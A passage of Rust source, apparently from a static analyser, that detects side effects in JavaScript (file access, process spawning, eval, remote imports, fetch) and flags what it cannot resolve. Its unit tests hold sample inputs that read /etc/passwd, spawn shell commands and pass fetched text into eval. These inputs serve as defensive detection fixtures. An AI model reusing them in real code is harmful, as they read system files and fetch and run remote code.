                if matches!(&m.object, Expression::CallExpression(c) if self.ctx.classify_call(c).is_some()) {
                    return false;
                }
            }
            _ => {}
        }
        match self.ctx.value_of(self.catalog, callee) {
            Some((BindingKind::Named { imported }, module)) if !is_local_spec(&module) => {
                self.resolve(call, &module, &imported);
                true
            }
            _ => false,
        }
    }

    fn match_call(&mut self, call: &CallExpression<'_>) {
        if let Expression::Identifier(id) = unwrap_callee(&call.callee) {
            if self.is_state_setter(id) {
                self.emit_known(call.span, call.callee.span());
                return;
            }
        }
        if self.travelled_call(call) {
            return;
        }
        match unwrap_callee(&call.callee) {
            Expression::Identifier(id) => match self.import_binding(id) {
                Some(b) => match &b.kind {
                    BindingKind::Named { imported } => self.resolve(call, &b.module, imported),
                    // the module itself, or an unnamed member of it, called as a function
                    BindingKind::Namespace | BindingKind::Default | BindingKind::Opaque => {
                        self.unmatched(call, &b.module)
                    }
                    BindingKind::GlobalAlias { name } => {
                        if let Some(entry) = self.tracked_global(name) {
                            self.emit_effect(call, entry);
                        }
                    }
                    BindingKind::GlobalObject => {}
                },
                None => self.global_call(call, id),
            },
            Expression::StaticMemberExpression(m) => self.member_call(call, m),
            // x[name](...): the member is chosen at runtime
            Expression::ComputedMemberExpression(m) => {
                match root_ident(&m.object).and_then(|id| self.import_binding(id)) {
                    Some(b) => match &b.kind {
                        BindingKind::GlobalObject => self.computed_on_global(call, &m.expression),
                        BindingKind::GlobalAlias { .. } => {}
                        _ => self.flag(call, UnresolvedReason::ComputedAccess),
                    },
                    None => {
                        if let Expression::Identifier(id) = &m.object {
                            if GLOBAL_OBJECTS.contains(&self.ctx.text(id.span)) && self.is_global(id) {
                                self.computed_on_global(call, &m.expression);
                            }
                        }
                    }
                }
            }
            _ => {}
        }
    }

    /// `new Function(...)`, `new vm.Script(...)`.
    fn match_new(&mut self, it: &NewExpression<'_>) {
        let cat = self.catalog;
        let mut found: Option<&Entry> = None;
        // Set when the callee names a member of a module, to report a miss.
        let mut module: Option<String> = None;

        match unwrap_callee(&it.callee) {
            Expression::Identifier(id) => match self.import_binding(id) {
                Some(b) => match &b.kind {
                    BindingKind::Named { imported } => {
                        found = cat.find_constructor(&b.module, imported);
                        module = Some(b.module.clone());
                    }
                    BindingKind::GlobalAlias { name } => found = self.tracked_global(name),
                    _ => {}
                },
                None => {
                    let name = self.ctx.text(id.span);
                    if let Some(entry) = self.tracked_global(name) {
                        if self.is_global(id) {
                            found = Some(entry);
                        } else {
                            self.flag_at(it.span, UnresolvedReason::AmbiguousBinding);
                        }
                    } else if self.is_global(id) && self.catalog.find_known("global", name).is_some() {
                        self.emit_known(it.span, it.callee.span());
                    }
                }
            },
            Expression::StaticMemberExpression(m) => {
                let name = self.ctx.text(m.property.span);
                match &m.object {
                    Expression::Identifier(id) => match self.import_binding(id) {
                        Some(b) => match &b.kind {
                            BindingKind::Namespace | BindingKind::Default => {
                                found = cat.find_constructor(&b.module, name);
                                module = Some(b.module.clone());
                            }
                            BindingKind::Named { .. } | BindingKind::Opaque => {
                                module = Some(b.module.clone());
                            }
                            BindingKind::GlobalObject => found = self.tracked_global(name),
                            BindingKind::GlobalAlias { .. } => {}
                        },
                        None => {
                            if GLOBAL_OBJECTS.contains(&self.ctx.text(id.span)) && self.is_global(id) {
                                found = self.tracked_global(name);
                            }
                        }
                    },
                    Expression::CallExpression(inner) => {
                        if let Some((Require::Literal(lit), _)) = self.ctx.classify_call(inner) {
                            let m = normalize_module(&lit);
                            found = cat.find_constructor(&m, name);
                            module = Some(m);
                        }
                    }
                    _ => {}
                }
            }
            _ => {}
        }

        if let Some(entry) = found {
            self.emit_parts(it.span, &it.callee, &it.arguments, entry);
        } else if let Some(m) = module {
            let reason = if cat.knows_module(&m) {
                UnresolvedReason::UncatalogedMember
            } else {
                UnresolvedReason::UncoveredModule
            };
            self.flag_in(it.span, reason, &m);
        }
    }

    /// A catalogued API used as a value, not called: `list.forEach(fs.readFile)`.
    fn indirect_member(&mut self, it: &StaticMemberExpression<'_>) {
        let name = self.ctx.text(it.property.span);
        let cat = self.catalog;
        let known = |module: &str| {
            cat.find_function(module, name).is_some() || cat.find_constructor(module, name).is_some()
        };
        let hit = match &it.object {
            Expression::Identifier(id) => match self.import_binding(id) {
                Some(b) => match &b.kind {
                    BindingKind::Namespace | BindingKind::Default => known(&b.module),
                    BindingKind::GlobalObject => self.tracked_global(name).is_some(),
                    _ => false,
                },
                None => {
                    GLOBAL_OBJECTS.contains(&self.ctx.text(id.span))
                        && self.is_global(id)
                        && self.tracked_global(name).is_some()
                }
            },
            Expression::CallExpression(inner) => match self.ctx.classify_call(inner) {
                Some((Require::Literal(lit), _)) => known(&normalize_module(&lit)),
                _ => false,
            },
            _ => false,
        };
        if hit {
            self.flag_at(it.span, UnresolvedReason::IndirectUse);
        }
    }

    /// A catalogued name used as a value: `run(eval)`, `setup(exec)`.
    fn indirect_ident(&mut self, it: &IdentifierReference<'_>) {
        // Being assigned to is not being used.
        if let (Some(s), Some(rid)) = (self.ctx.scoping, it.reference_id.get()) {
            if !s.get_reference(rid).is_read() {
                return;
            }
        }
        let cat = self.catalog;
        let hit = match self.import_binding(it) {
            Some(b) => match &b.kind {
                BindingKind::Named { imported } => {
                    cat.find_function(&b.module, imported).is_some()
                        || cat.find_constructor(&b.module, imported).is_some()
                }
                BindingKind::GlobalAlias { .. } => true,
                _ => false,
            },
            None => {
                let name = self.ctx.text(it.span);
                self.is_global(it) && self.tracked_global(name).is_some()
            }
        };
        if hit {
            self.flag_at(it.span, UnresolvedReason::IndirectUse);
        }
    }
}

impl<'a> Visit<'a> for Matcher<'_> {
    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        self.ctx.consumed.insert(key(unwrap_callee(&it.callee).span()));
        match self.require_scope(it) {
            Some(true) => {
                if !self.ctx.handled.contains(&it.span.start) {
                    if let Some((outcome, sp)) = self.ctx.classify_call(it) {
                        self.ctx.emit_require(&outcome, sp);
                    }
                }
            }
            Some(false) => self.flag(it, UnresolvedReason::AmbiguousBinding),
            None => {}
        }
        if self.require_scope(it) != Some(true) && !self.ctx.handled.contains(&it.span.start) {
            if let Some((outcome, sp)) = self.ctx.loaded(it) {
                self.ctx.emit_require(&outcome, sp);
            }
        }
        self.match_call(it);
        walk::walk_call_expression(self, it);
    }

    fn visit_new_expression(&mut self, it: &NewExpression<'a>) {
        self.ctx.consumed.insert(key(unwrap_callee(&it.callee).span()));
        self.match_new(it);
        walk::walk_new_expression(self, it);
    }

    fn visit_static_member_expression(&mut self, it: &StaticMemberExpression<'a>) {
        if !self.ctx.consumed.contains(&key(it.span)) {
            self.indirect_member(it);
        }
        walk::walk_static_member_expression(self, it);
    }

    fn visit_identifier_reference(&mut self, it: &IdentifierReference<'a>) {
        if !self.ctx.consumed.contains(&key(it.span)) {
            self.indirect_ident(it);
        }
    }

    fn visit_import_expression(&mut self, it: &ImportExpression<'a>) {
        let literal = match &it.source {
            Expression::StringLiteral(lit) => self.ctx.literal(lit),
            _ => None,
        };
        match literal {
            Some(m) => self.ctx.import_fact(it.span, &m),
            None => {
                let t = self.ctx.text(it.span);
                self.ctx.unresolved(it.span, UnresolvedReason::DynamicRequire, t);
            }
        }
        walk::walk_import_expression(self, it);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use forge_analysis_schema::Effect;

    fn run(name: &str, src: &str) -> FileImports {
        analyze_file(&RelPath::new(name).unwrap(), src, &Catalog::node_defaults()).unwrap()
    }

    fn count(f: &FileImports, kind: FactKind) -> usize {
        f.facts.iter().filter(|x| x.kind() == kind).count()
    }

    fn reasons(f: &FileImports) -> Vec<UnresolvedReason> {
        f.facts.iter().filter_map(|x| x.unresolved).collect()
    }

    fn effect(f: &FileImports) -> Option<(Effect, Option<String>)> {
        f.facts.iter().find(|x| x.kind() == FactKind::Effect).map(|x| {
            (x.effect.unwrap(), x.detail().map(|d| d.text().to_string()))
        })
    }

    // ---- require() and import() anywhere ----

    #[test]
    fn require_inside_a_function_is_found() {
        let f = run("a.js", r#"function f() { const fs = require("fs"); return fs; }"#);
        assert_eq!(count(&f, FactKind::Import), 1);
        assert!(reasons(&f).is_empty());
    }

    #[test]
    fn require_as_an_argument_is_found() {
        let f = run("a.js", r#"app.use(require("./routes"));"#);
        assert_eq!(count(&f, FactKind::Import), 1);
    }

    #[test]
    fn require_deep_in_classes_and_arrows_is_found() {
        let f = run("a.js", r#"class A { m() { return () => require("os"); } }"#);
        assert_eq!(count(&f, FactKind::Import), 1);
    }

    #[test]
    fn top_level_requires_are_not_reported_twice() {
        let f = run("a.js", r#"const fs = require("fs"); const x = 1;"#);
        assert_eq!(count(&f, FactKind::Import), 1);
        assert!(f.table.lookup("fs").is_some());
    }

    #[test]
    fn a_local_require_is_reported_not_trusted() {
        let f = run("a.js", r#"function f(require) { return require("x"); }"#);
        assert_eq!(count(&f, FactKind::Import), 0);
        assert_eq!(reasons(&f), vec![UnresolvedReason::AmbiguousBinding]);
    }

    #[test]
    fn a_dynamic_nested_require_is_unresolved() {
        let f = run("a.js", "function f(n) { return require(n); }");
        assert_eq!(count(&f, FactKind::Import), 0);
        assert_eq!(reasons(&f), vec![UnresolvedReason::DynamicRequire]);
    }

    #[test]
    fn import_with_a_literal_is_an_import_fact() {
        let f = run("a.js", r#"async function f() { return await import("./a.js"); }"#);
        assert_eq!(count(&f, FactKind::Import), 1);
        assert!(reasons(&f).is_empty());
    }

    #[test]
    fn import_with_a_computed_source_is_unresolved() {
        let f = run("a.js", "async function f(n) { return import(n); }");
        assert_eq!(count(&f, FactKind::Import), 0);
        assert_eq!(reasons(&f), vec![UnresolvedReason::DynamicRequire]);
    }

    #[test]
    fn a_file_with_syntax_errors_gives_one_parse_failed_fact_only() {
        let f = run("a.js", "function (");
        assert_eq!(f.facts.len(), 1);
        assert_eq!(reasons(&f), vec![UnresolvedReason::ParseFailed]);
    }

    #[test]
    fn non_source_files_are_not_analysed() {
        let c = Catalog::node_defaults();
        assert!(analyze_file(&RelPath::new("notes.txt").unwrap(), "hello", &c).is_none());
    }

    #[test]
    fn every_fact_is_valid_and_ids_are_distinct() {
        let f = run("a.js", "function f() { require(\"a\"); require(\"b\"); }\nrequire(\"c\");");
        assert_eq!(f.facts.len(), 3);
        let mut ids: Vec<_> = f.facts.iter().map(|x| x.id().clone()).collect();
        ids.sort();
        ids.dedup();
        assert_eq!(ids.len(), 3);
        assert!(f.facts.iter().all(|x| x.validate().is_empty()));
    }

    // ---- catalog matching ----

    #[test]
    fn a_namespace_call_matches_the_catalog() {
        let f = run("a.js", r#"const fs = require("fs"); fs.readFile("/etc/passwd");"#);
        assert_eq!(effect(&f), Some((Effect::FsRead, Some("/etc/passwd".into()))));
        assert_eq!(count(&f, FactKind::Call), 1);
        assert!(f.facts.iter().all(|x| x.validate().is_empty()));
    }

    #[test]
    fn a_computed_path_is_reported_beside_the_effect() {
        let f = run("a.js", r#"import fs from "fs"; fs.writeFileSync(p, d);"#);
        assert_eq!(effect(&f), Some((Effect::FsWrite, None)));
        assert_eq!(reasons(&f), vec![UnresolvedReason::ComputedAccess]);
    }

    #[test]
    fn a_destructured_alias_matches() {
        let f = run("a.js", r#"const { readFile: rf } = require("fs"); rf("a");"#);
        assert_eq!(effect(&f), Some((Effect::FsRead, Some("a".into()))));
    }

    #[test]
    fn a_named_es_import_matches() {
        let f = run("a.js", r#"import { exec } from "child_process"; exec("ls -la");"#);
        assert_eq!(effect(&f), Some((Effect::ProcessSpawn, Some("ls -la".into()))));
    }

    #[test]
    fn require_then_member_call_matches() {
        let f = run("a.js", r#"require("fs").unlinkSync("x");"#);
        assert_eq!(effect(&f), Some((Effect::FsDelete, Some("x".into()))));
        assert_eq!(count(&f, FactKind::Import), 1);
    }

    #[test]
    fn a_shadowed_name_is_not_the_import() {
        let f = run("a.js", r#"const fs = require("fs"); function f(fs) { fs.readFile("x"); }"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::UnknownReceiver]);
    }

    #[test]
    fn a_state_setter_from_react_is_a_known_call() {
        let f = run("a.js", r#"import { useState, useReducer } from "react";
function C() { const [a, setA] = useState(0); const [, setB] = useState(1); const [s, dispatch] = useReducer(r, 0); setA(1); setB(2); dispatch({}); }"#);
        assert_eq!(count(&f, FactKind::Call), 3, "{:?}", reasons(&f));
    }

    #[test]
    fn a_state_setter_through_the_react_namespace_is_known() {
        let f = run("a.js", r#"import React from "react"; function C() { const [a, setA] = React.useState(0); setA(1); }"#);
        assert_eq!(count(&f, FactKind::Call), 1);
    }

    #[test]
    fn a_setter_looking_name_is_not_trusted_without_react() {
        let f = run("a.js", r#"import { useState } from "./mine.js"; function C() { const [a, setA] = useState(0); setA(1); }
function D(setB) { setB(1); } function E() { const [a, setC] = other(); setC(1); }"#);
        assert_eq!(count(&f, FactKind::Call), 0);
    }

    #[test]
    fn a_reassigned_setter_is_not_trusted() {
        let f = run("a.js", r#"import { useState } from "react"; function C() { let [a, setA] = useState(0); setA = evil; setA(1); }"#);
        assert_eq!(count(&f, FactKind::Call), 0);
    }

    #[test]
    fn built_in_globals_are_known_calls_when_not_shadowed() {
        let f = run("a.js", "String(1); Math.max(1,2); JSON.parse(x); new Error('e'); console.log(1); clearInterval(h); Object.keys(o); Promise.resolve(1);");
        assert!(reasons(&f).is_empty(), "{:?}", reasons(&f));
        assert_eq!(count(&f, FactKind::Call), 8);
        assert_eq!(count(&f, FactKind::Effect), 0);
    }

    #[test]
    fn a_shadowed_built_in_is_not_trusted() {
        let f = run("a.js", "function f(Math, String) { Math.max(1); String(2); } const JSON = x; JSON.parse(1);");
        assert_eq!(count(&f, FactKind::Call), 0);
    }

    #[test]
    fn a_built_in_member_the_catalog_does_not_list_is_not_a_known_call() {
        let f = run("a.js", "Math.nope(1); JSON.nope(2);");
        assert_eq!(count(&f, FactKind::Call), 0);
    }

    #[test]
    fn a_method_on_a_standard_global_is_not_an_unknown_receiver() {
        let f = run("a.js", "Promise.resolve().then(() => 1); JSON.parse(x); Object.keys(o);");
        assert!(reasons(&f).is_empty(), "{:?}", reasons(&f));
    }

    #[test]
    fn a_shadowed_standard_global_is_still_an_unknown_receiver() {
        let f = run("a.js", "function f(Promise) { Promise.resolve(1); }");
        assert_eq!(reasons(&f), vec![UnresolvedReason::UnknownReceiver]);
    }

    #[test]
    fn a_method_of_a_name_imported_from_our_own_file_is_not_an_uncovered_module() {
        let f = run("a.js", r#"import { TABS } from "./tabs.js"; TABS.map(t => t);"#);
        assert!(reasons(&f).is_empty(), "{:?}", reasons(&f));
        let g = run("a.js", r#"import { TABS } from "left-pad"; TABS.map(t => t);"#);
        assert_eq!(reasons(&g), vec![UnresolvedReason::UncoveredModule]);
    }

    #[test]
    fn an_untraceable_receiver_with_a_catalogued_name_is_unresolved() {
        let f = run("a.js", r#"function f(x) { x.readFile("a"); }"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::UnknownReceiver]);
    }

    #[test]
    fn an_uncatalogued_member_of_a_covered_module_is_reported() {
        let f = run("a.js", r#"const fs = require("fs"); fs.watch("a");"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::UncatalogedMember]);
    }

    #[test]
    fn a_binding_made_inside_a_function_is_used_there() {
        let f = run("a.js", r#"function f() { const fs = require("fs"); fs.readFile("x"); }"#);
        assert_eq!(effect(&f), Some((Effect::FsRead, Some("x".into()))));
        assert_eq!(count(&f, FactKind::Import), 1);
    }

    #[test]
    fn a_function_may_use_a_binding_declared_after_it() {
        let f = run("a.js", r#"function f() { fs.readFile("x"); } const fs = require("fs");"#);
        assert_eq!(effect(&f), Some((Effect::FsRead, Some("x".into()))));
    }

    #[test]
    fn a_computed_member_call_on_a_covered_module_is_reported() {
        let f = run("a.js", r#"const fs = require("fs"); fs[name]("x");"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::ComputedAccess]);
    }

    #[test]
    fn an_escaped_path_literal_is_not_interpreted() {
        let f = run("a.js", r#"const fs = require("fs"); fs.readFile("a\u0062");"#);
        assert_eq!(effect(&f), Some((Effect::FsRead, None)));
        assert_eq!(reasons(&f), vec![UnresolvedReason::UnsupportedSyntax]);
    }

    #[test]
    fn a_deeper_path_in_a_covered_module_is_reported() {
        let f = run("a.js", r#"const fs = require("fs"); fs.promises.readFile("x");"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::UncatalogedMember]);
    }

    #[test]
    fn a_member_call_on_a_dynamic_require_reports_only_the_require() {
        let f = run("a.js", r#"require(name).readFile("x");"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::DynamicRequire]);
    }

    // ---- code-load sinks ----

    #[test]
    fn eval_with_a_literal_is_a_code_load_fact() {
        let f = run("a.js", r#"eval("1+1");"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, Some("1+1".into()))));
        assert_eq!(count(&f, FactKind::Call), 1);
        assert!(reasons(&f).is_empty());
    }

    #[test]
    fn eval_of_a_variable_reports_computed_code() {
        let f = run("a.js", "eval(code);");
        assert_eq!(effect(&f), Some((Effect::CodeLoad, None)));
        assert_eq!(reasons(&f), vec![UnresolvedReason::Eval]);
    }

    #[test]
    fn every_argument_of_the_function_constructor_is_code() {
        for src in [
            "new Function('a', body);",
            "Function('a', 'b', make());",
            "new Function(name, 'return 1');",
            "new Function(...parts);",
        ] {
            assert_eq!(reasons(&run("a.js", src)), vec![UnresolvedReason::Eval], "{src}");
        }
        for src in ["new Function('a', 'b', 'return a');", "new Function();"] {
            assert!(reasons(&run("a.js", src)).is_empty(), "{src}");
        }
    }

    #[test]
    fn new_function_is_a_code_load() {
        let f = run("a.js", r#"new Function("return 1");"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, Some("return 1".into()))));
        assert!(reasons(&f).is_empty());
    }

    #[test]
    fn function_called_without_new_is_a_code_load() {
        let f = run("a.js", "Function(body)();");
        assert_eq!(effect(&f), Some((Effect::CodeLoad, None)));
        assert_eq!(reasons(&f), vec![UnresolvedReason::Eval]);
    }

    #[test]
    fn vm_run_calls_are_code_loads() {
        let f = run("a.js", r#"const vm = require("vm"); vm.runInThisContext(src);"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, None)));
        assert_eq!(reasons(&f), vec![UnresolvedReason::Eval]);
    }

    #[test]
    fn new_vm_script_is_a_code_load() {
        let f = run("a.js", r#"const vm = require("vm"); new vm.Script("1");"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, Some("1".into()))));
    }

    #[test]
    fn a_named_import_of_the_vm_constructor_matches() {
        let f = run("a.js", r#"import { Script } from "vm"; new Script(s);"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, None)));
        assert_eq!(reasons(&f), vec![UnresolvedReason::Eval]);
    }

    #[test]
    fn a_local_function_named_like_a_sink_is_not_trusted() {
        let f = run("a.js", r#"function f() { function Function(s) { return s; } return Function("x"); }"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::AmbiguousBinding]);
    }

    #[test]
    fn eval_through_the_global_object_is_found() {
        let f = run("a.js", "globalThis.eval(x);");
        assert_eq!(effect(&f), Some((Effect::CodeLoad, None)));
        assert_eq!(reasons(&f), vec![UnresolvedReason::Eval]);
    }

    #[test]
    fn indirect_eval_is_found() {
        let f = run("a.js", r#"(0, eval)("1");"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, Some("1".into()))));
    }

    #[test]
    fn a_literal_computed_key_on_the_global_object_is_found() {
        let f = run("a.js", r#"window["eval"]("1");"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, Some("1".into()))));
    }

    #[test]
    fn a_computed_key_on_the_global_object_is_reported() {
        let f = run("a.js", r#"globalThis[name]("1");"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::ComputedAccess]);
    }

    #[test]
    fn constructor_dot_constructor_is_reported_as_reflection() {
        let f = run("a.js", r#"[].constructor.constructor("return 1")();"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::Reflection]);
    }

    #[test]
    fn a_remote_dynamic_import_is_a_dynamic_load() {
        let f = run("a.js", r#"async function f() { await import("https://example.com/x.js"); }"#);
        assert_eq!(count(&f, FactKind::Import), 1);
        assert_eq!(effect(&f), Some((Effect::DynamicLoad, Some("https://example.com/x.js".into()))));
        assert!(reasons(&f).is_empty());
    }

    #[test]
    fn a_remote_static_import_is_a_dynamic_load() {
        let f = run("a.js", r#"import x from "https://example.com/x.js";"#);
        assert_eq!(effect(&f), Some((Effect::DynamicLoad, Some("https://example.com/x.js".into()))));
    }

    #[test]
    fn similar_names_are_not_sinks() {
        let f = run("a.js", r#"evaluate(x); myeval("1"); obj.eval("1");"#);
        assert!(effect(&f).is_none());
        assert!(reasons(&f).is_empty());
    }


    // ---- silences closed ----

    #[test]
    fn a_module_the_catalog_does_not_cover_is_reported() {
        let f = run("a.js", r#"const zlib = require("zlib"); zlib.gzipSync("a");"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::UncoveredModule]);
    }

    #[test]
    fn calling_an_uncovered_module_itself_is_reported() {
        let f = run("a.js", r#"const express = require("express"); express();"#);
        assert_eq!(reasons(&f), vec![UnresolvedReason::UncoveredModule]);
    }

    #[test]
    fn an_uncatalogued_constructor_of_a_covered_module_is_reported() {
        let f = run("a.js", r#"const http = require("http"); new http.Agent();"#);
        assert_eq!(reasons(&f), vec![UnresolvedReason::UncatalogedMember]);
    }

    fn modules(f: &FileImports) -> Vec<Option<String>> {
        f.facts.iter().filter(|x| x.unresolved.is_some()).map(|x| x.module.as_ref().map(|m| m.text().to_string())).collect()
    }

    #[test]
    fn a_call_known_to_have_no_effect_is_a_call_fact_and_nothing_unseen() {
        let f = run("a.js", "import path from 'path';\nexport const p = path.join('a', 'b');\n");
        assert!(f.facts.iter().any(|x| x.kind() == FactKind::Call));
        assert!(!f.facts.iter().any(|x| x.kind() == FactKind::Unresolved || x.kind() == FactKind::Effect));
    }

    #[test]
    fn a_member_of_a_known_module_that_is_not_listed_is_still_reported() {
        let f = run("a.js", "import path from 'path';\nexport const p = path.mystery('a');\n");
        assert_eq!(reasons(&f), vec![UnresolvedReason::UncatalogedMember]);
    }

    #[test]
    fn file_metadata_reads_are_fs_read_effects() {
        let f = run("a.js", "import fs from 'fs';\nexport const e = fs.existsSync('x.txt');\n");
        assert!(f.facts.iter().any(|x| x.effect == Some(Effect::FsRead)));
    }

    #[test]
    fn a_call_into_a_module_records_which_module() {
        let f = run("a.js", r#"const zlib = require("node:zlib"); zlib.gzipSync("a"); import React from "react"; React.createElement("div");"#);
        assert_eq!(modules(&f), vec![Some("zlib".to_string()), Some("react".to_string())]);
        let g = run("b.js", r#"const ws = require("ws"); new ws.Server();"#);
        assert_eq!(modules(&g), vec![Some("ws".to_string())]);
    }

    #[test]
    fn an_unresolved_fact_that_is_not_a_module_call_has_no_module() {
        let f = run("a.js", "eval(x);");
        assert_eq!(modules(&f), vec![None]);
    }

    #[test]
    fn a_constructor_of_an_uncovered_module_is_reported() {
        let f = run("a.js", r#"const ws = require("ws"); new ws.Server();"#);
        assert_eq!(reasons(&f), vec![UnresolvedReason::UncoveredModule]);
    }

    // ---- aliases ----

    #[test]
    fn an_alias_of_a_member_is_followed() {
        let f = run("a.js", r#"const fs = require("fs"); const r = fs.readFile; r("/etc/passwd");"#);
        assert_eq!(effect(&f), Some((Effect::FsRead, Some("/etc/passwd".into()))));
        assert!(reasons(&f).is_empty());
    }

    #[test]
    fn destructuring_from_a_namespace_is_followed() {
        let f = run("a.js", r#"import fs from "fs"; const { readFile } = fs; readFile("a");"#);
        assert_eq!(effect(&f), Some((Effect::FsRead, Some("a".into()))));
    }

    #[test]
    fn an_alias_of_a_namespace_is_followed() {
        let f = run("a.js", r#"const fs = require("fs"); const a = fs; a.unlinkSync("x");"#);
        assert_eq!(effect(&f), Some((Effect::FsDelete, Some("x".into()))));
    }

    #[test]
    fn aliases_of_aliases_are_followed() {
        let f = run("a.js", r#"const fs = require("fs"); const a = fs; const r = a.readFile; r("x");"#);
        assert_eq!(effect(&f), Some((Effect::FsRead, Some("x".into()))));
    }

    #[test]
    fn an_alias_of_eval_is_a_code_load() {
        let f = run("a.js", r#"const e = eval; e("1");"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, Some("1".into()))));
        assert!(reasons(&f).is_empty());
    }

    #[test]
    fn an_alias_of_the_global_object_is_followed() {
        let f = run("a.js", r#"const g = globalThis; g.eval("1");"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, Some("1".into()))));
    }

    #[test]
    fn destructuring_eval_from_the_global_object_is_followed() {
        let f = run("a.js", r#"const { eval: e } = globalThis; e("1");"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, Some("1".into()))));
    }

    #[test]
    fn an_alias_of_function_can_be_constructed() {
        let f = run("a.js", r#"const F = Function; new F("return 1");"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, Some("return 1".into()))));
    }

    #[test]
    fn a_reassigned_alias_says_both_what_it_may_do_and_that_it_changes() {
        // Nothing is ordered here, so `r("x")` may still be `readFile`. Saying nothing let a later
        // `r = null` hide a call that had already happened.
        let f = run("a.js", r#"const fs = require("fs"); let r = fs.readFile; r = other; r("x");"#);
        assert_eq!(effect(&f), Some((Effect::FsRead, Some("x".into()))));
        assert_eq!(reasons(&f), vec![UnresolvedReason::AmbiguousBinding]);
    }

    #[test]
    fn an_alias_of_an_uncovered_member_is_reported_when_called() {
        let f = run("a.js", r#"const zlib = require("zlib"); const j = zlib.gzipSync; j("a");"#);
        assert_eq!(reasons(&f), vec![UnresolvedReason::UncoveredModule]);
    }

    #[test]
    fn an_alias_of_a_deeper_path_is_reported_when_called() {
        let f = run("a.js", r#"const fs = require("fs"); const r = fs.promises.readFile; r("x");"#);
        assert_eq!(reasons(&f), vec![UnresolvedReason::UncatalogedMember]);
    }

    #[test]
    fn an_alias_through_a_computed_key_is_reported() {
        let f = run("a.js", r#"const fs = require("fs"); const r = fs[name]; r("x");"#);
        let r = reasons(&f);
        assert!(r.contains(&UnresolvedReason::ComputedAccess));
        assert!(r.contains(&UnresolvedReason::UncatalogedMember));
    }

    // ---- catalogued APIs used as values ----

    #[test]
    fn passing_a_catalogued_member_as_a_value_is_reported() {
        let f = run("a.js", r#"const fs = require("fs"); [1].forEach(fs.readFile);"#);
        assert_eq!(reasons(&f), vec![UnresolvedReason::IndirectUse]);
    }

    #[test]
    fn passing_eval_as_a_value_is_reported() {
        let f = run("a.js", "run(eval);");
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::IndirectUse]);
    }

    #[test]
    fn calling_through_call_or_apply_is_reported() {
        let f = run("a.js", r#"const fs = require("fs"); fs.readFile.call(null, "x");"#);
        let r = reasons(&f);
        assert!(r.contains(&UnresolvedReason::IndirectUse));
        assert!(r.contains(&UnresolvedReason::UncatalogedMember));
    }

    #[test]
    fn passing_a_named_import_as_a_value_is_reported() {
        let f = run("a.js", r#"import { exec } from "child_process"; setup(exec);"#);
        assert_eq!(reasons(&f), vec![UnresolvedReason::IndirectUse]);
    }

    // ---- network globals ----

    #[test]
    fn fetch_with_a_literal_url_is_a_network_effect() {
        let f = run("a.js", r#"fetch("https://example.com/x");"#);
        assert_eq!(effect(&f), Some((Effect::NetOut, Some("https://example.com/x".into()))));
        assert_eq!(count(&f, FactKind::Call), 1);
        assert!(reasons(&f).is_empty());
    }

    #[test]
    fn fetch_with_a_computed_url_is_reported() {
        let f = run("a.js", "fetch(u);");
        assert_eq!(effect(&f), Some((Effect::NetOut, None)));
        assert_eq!(reasons(&f), vec![UnresolvedReason::ComputedAccess]);
    }

    #[test]
    fn fetch_through_the_global_object_or_an_alias_is_found() {
        let f = run("a.js", r#"globalThis.fetch("a");"#);
        assert_eq!(effect(&f), Some((Effect::NetOut, Some("a".into()))));
        let f = run("a.js", r#"const g = fetch; g("b");"#);
        assert_eq!(effect(&f), Some((Effect::NetOut, Some("b".into()))));
    }

    #[test]
    fn a_local_fetch_is_not_trusted() {
        let f = run("a.js", r#"function f(fetch) { return fetch("x"); }"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::AmbiguousBinding]);
    }

    #[test]
    fn websocket_and_xhr_constructors_are_network_effects() {
        let f = run("a.js", r#"new WebSocket("wss://example.com/s");"#);
        assert_eq!(effect(&f), Some((Effect::NetOut, Some("wss://example.com/s".into()))));
        let f = run("a.js", "new XMLHttpRequest();");
        assert_eq!(effect(&f), Some((Effect::NetOut, None)));
        assert!(reasons(&f).is_empty());
    }

    // ---- network data reaching a sink ----

    fn flows(name: &str, src: &str) -> Vec<(String, String)> {
        let a = analyze_file_full(&RelPath::new(name).unwrap(), src, &Catalog::node_defaults())
            .unwrap();
        let text = |s: OxcSpan| src[s.start as usize..s.end as usize].to_string();
        a.flows.iter().map(|h| (text(h.sink), text(h.origin))).collect()
    }

    #[test]
    fn fetched_text_reaching_eval_is_a_flow() {
        let f = flows(
            "a.js",
            "async function f() { const t = await (await fetch(u)).text(); eval(t); }",
        );
        assert_eq!(f, vec![("eval(t)".to_string(), "fetch(u)".to_string())]);
    }

    #[test]
    fn a_method_called_on_fetched_data_is_a_flow_that_calls_it() {
        let src = "async function f() { const vuln = await fetch(server); await vuln.scan(); }";
        let a = analyze_file_full(&RelPath::new("a.js").unwrap(), src, &Catalog::node_defaults()).unwrap();
        let hits: Vec<_> = a.flows.iter().filter(|h| h.callee).collect();
